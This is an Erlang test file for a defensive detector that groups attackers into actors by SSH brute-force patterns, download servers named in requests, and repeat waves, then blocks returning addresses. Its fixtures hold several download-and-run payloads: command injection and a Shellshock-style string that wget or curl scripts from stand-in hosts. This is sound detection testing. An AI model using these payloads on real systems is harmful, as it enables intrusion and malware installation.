%% SPDX-FileCopyrightText: 2026 The Antodon authors
%% SPDX-License-Identifier: Apache-2.0
%%
%% detect_actors_test.erl — an attacker recognised by what it does, not by
%% its addresses: fingerprints, matching (never on one public list alone),
%% download servers in requests, and the cycle: a wave makes an actor, a
%% second wave from new addresses is "back", its addresses blocked at once,
%% the scanner before it among the sources; kept across a restart.
-module(detect_actors_test).
-include_lib("eunit/include/eunit.hrl").

-define(DAY, 86_400_000).
-define(T0, 1_798_000_000_000).

ssh(Ip, User, T) ->
    #{<<"class_uid">> => 3002, <<"status_id">> => 2, <<"time">> => T,
      <<"src_endpoint">> => #{<<"ip">> => Ip}, <<"user">> => #{<<"name">> => User}}.
web(Ip, Path, UA, T) ->
    #{<<"class_uid">> => 4002, <<"time">> => T, <<"src_endpoint">> => #{<<"ip">> => Ip},
      <<"url">> => #{<<"path">> => Path}, <<"http_request">> => #{<<"user_agent">> => UA}}.
scan(Ip, Port, T) ->
    #{<<"class_uid">> => 4001, <<"time">> => T, <<"src_endpoint">> => #{<<"ip">> => Ip},
      <<"dst_endpoint">> => #{<<"port">> => Port}}.

-define(LIST, [<<"root">>, <<"admin">>, <<"ubuntu">>, <<"oracle">>, <<"test">>, <<"git">>]).

%% an address working through the list, one try every Gap seconds
brute(Ip, Start, Gap) ->
    lists:foldl(fun({I, U}, F) -> detect_actor_fp:add(ssh, ssh(Ip, U, Start + I * Gap * 1000), Ip, F) end,
                detect_actor_fp:new(), lists:enumerate(lists:append([?LIST, ?LIST]))).

payload_test() ->
    ?assertEqual([<<"198.18.5.5">>],
                 detect_actor_fp:payload_hosts(<<"/shell?cd+/tmp;wget+http://198.18.5.5/x.sh;sh+x.sh">>)),
    ?assertEqual([<<"198.18.9.9">>], detect_actor_fp:payload_hosts(<<"/cgi-bin/x?c=%2Fbin%2Fsh+-c+%22curl+198.18.9.9%2Fa%22">>)),
    ?assertEqual([<<"dl.bad.example">>], detect_actor_fp:payload_hosts(<<"/ Mozilla () { :; }; wget https://dl.bad.example/b">>)),
    ?assertEqual([], detect_actor_fp:payload_hosts(<<"/index.php?page=about">>)),
    F = detect_actor_fp:add(web, web(<<"198.18.1.1">>, <<"/x?a=wget%20http%3A%2F%2F198.18.5.5%2Fm">>, <<"curl/8">>, ?T0),
                            <<"198.18.1.1">>, detect_actor_fp:new()),
    #{payload_hosts := [<<"198.18.5.5">>], paths := [<<"/x">>]} = detect_actor_fp:summary(F).

match_test() ->
    A = brute(<<"198.18.1.1">>, ?T0, 30), B = brute(<<"198.19.7.7">>, ?T0 + ?DAY, 31),
    %% the same list, the same rhythm: one actor
    ?assert(detect_actor_fp:match(A, B)),
    #{agree := Ag} = detect_actor_fp:similarity(A, B),
    ?assert(lists:member(creds, Ag) andalso lists:member(rhythm, Ag)),
    %% the same public list, another rhythm entirely: not on the list alone
    C = brute(<<"198.19.8.8">>, ?T0, 600),
    ?assertNot(detect_actor_fp:match(A, C)).

cycle_test() ->
    Dir = filename:join(element(2, file:get_cwd()), "_build/test/actors_" ++ integer_to_list(erlang:unique_integer([positive]))),
    Me = self(),
    persistent_term:put({?MODULE, now}, ?T0),
    Start = fun() ->
                case whereis(detect_actors) of undefined -> ok; Old -> gen_server:stop(Old) end,
                {ok, P} = detect_actors:start_link(#{dir => Dir, tick_ms => 3_600_000,
                                                     now => fun() -> persistent_term:get({?MODULE, now}) end,
                                                     raise => fun(I, K, F) -> Me ! {raised, I, K, F}, ok end,
                                                     request => fun(I, Ip, R) -> Me ! {block, I, Ip, R}, ok end}),
                unlink(P)
            end,
    Feed = fun(Ip, T0) ->
               [detect_actors:observe(ssh, ssh(Ip, U, T0 + I * 30_000), false)
                || {I, U} <- lists:enumerate(lists:append([?LIST, ?LIST]))],
               detect_actors:observe(web, web(Ip, <<"/sh?c=wget+http://198.18.5.5/bot">>, <<"x">>, T0 + 500_000), false)
           end,
    Tick = fun(At) -> persistent_term:put({?MODULE, now}, At), ok = gen_server:call(detect_actors, tick) end,
    try
        Start(),
        %% wave 1: three addresses, one actor
        [Feed(Ip, ?T0) || Ip <- [<<"198.18.1.1">>, <<"198.18.1.2">>, <<"198.18.2.3">>]],
        Tick(?T0 + 600_000),
        [#{id := Id, addresses := 3, waves := 1}] = detect_actors:actors(),
        %% its download server: a finding; no "back" yet, no blocks
        Msgs1 = drain(),
        ?assert(lists:any(fun({raised, _, K, _}) -> K =:= <<"actor:", Id/binary, ":payload">>; (_) -> false end, Msgs1)),
        [] = [B || {block, _, _, _} = B <- Msgs1],
        %% a restart keeps it
        Start(),
        [#{id := Id}] = detect_actors:actors(),
        %% three days later: a scanner probes SSH, then new addresses do the same as before
        W2 = ?T0 + 3 * ?DAY,
        detect_actors:observe(scan, scan(<<"198.19.50.5">>, 22, W2 - 3_600_000), false),
        [Feed(Ip, W2) || Ip <- [<<"198.19.7.7">>, <<"198.19.7.8">>]],
        Tick(W2 + 600_000),
        [#{id := Id, addresses := 5, waves := 2}] = detect_actors:actors(),
        Msgs2 = drain(),
        ?assert(lists:any(fun({raised, <<"firewall">>, K, #{title := T}}) ->
                                  K =:= <<"actor:", Id/binary, ":wave:2">> andalso binary:match(T, <<"is back: wave 2">>) =/= nomatch;
                             (_) -> false end, Msgs2)),
        ?assertEqual([<<"198.19.7.7">>, <<"198.19.7.8">>], lists:sort([Ip || {block, _, Ip, _} <- Msgs2])),
        %% where it points to: the download server, the scanner, the first address, its network
        {ok, #{sources := Srcs}} = detect_actors:actor(Id),
        ?assertMatch([#{kind := download_server, confidence := high, value := <<"198.18.5.5">>} | _], Srcs),
        [#{value := <<"198.19.50.5">>, ports := [22]}] = [S || #{kind := scanner} = S <- Srcs],
        %% a restart a day later replays the second wave's attempts: they teach, they do not act
        Start(),
        _ = [Feed(Ip, W2) || Ip <- [<<"198.19.7.7">>, <<"198.19.7.8">>]],
        [detect_actors:observe(ssh, ssh(<<"198.19.9.9">>, U, W2 + I * 30_000), true) || {I, U} <- lists:enumerate(lists:append([?LIST, ?LIST]))],
        Tick(W2 + ?DAY),
        [] = [M || M <- drain(), element(1, M) =:= block orelse element(1, M) =:= raised],
        [#{id := Id, waves := 2}] = detect_actors:actors(),
        [#{kind := first_address}] = [S || #{kind := first_address} = S <- Srcs],
        ?assertEqual([<<"198.18.1.0/24">>, <<"198.19.7.0/24">>], lists:sort([V || #{kind := network, value := V, addresses := 2} <- Srcs]))
    after
        catch gen_server:stop(detect_actors),
        persistent_term:erase({?MODULE, now}),
        file:del_dir_r(Dir)
    end.

drain() -> receive M -> [M | drain()] after 100 -> [] end.
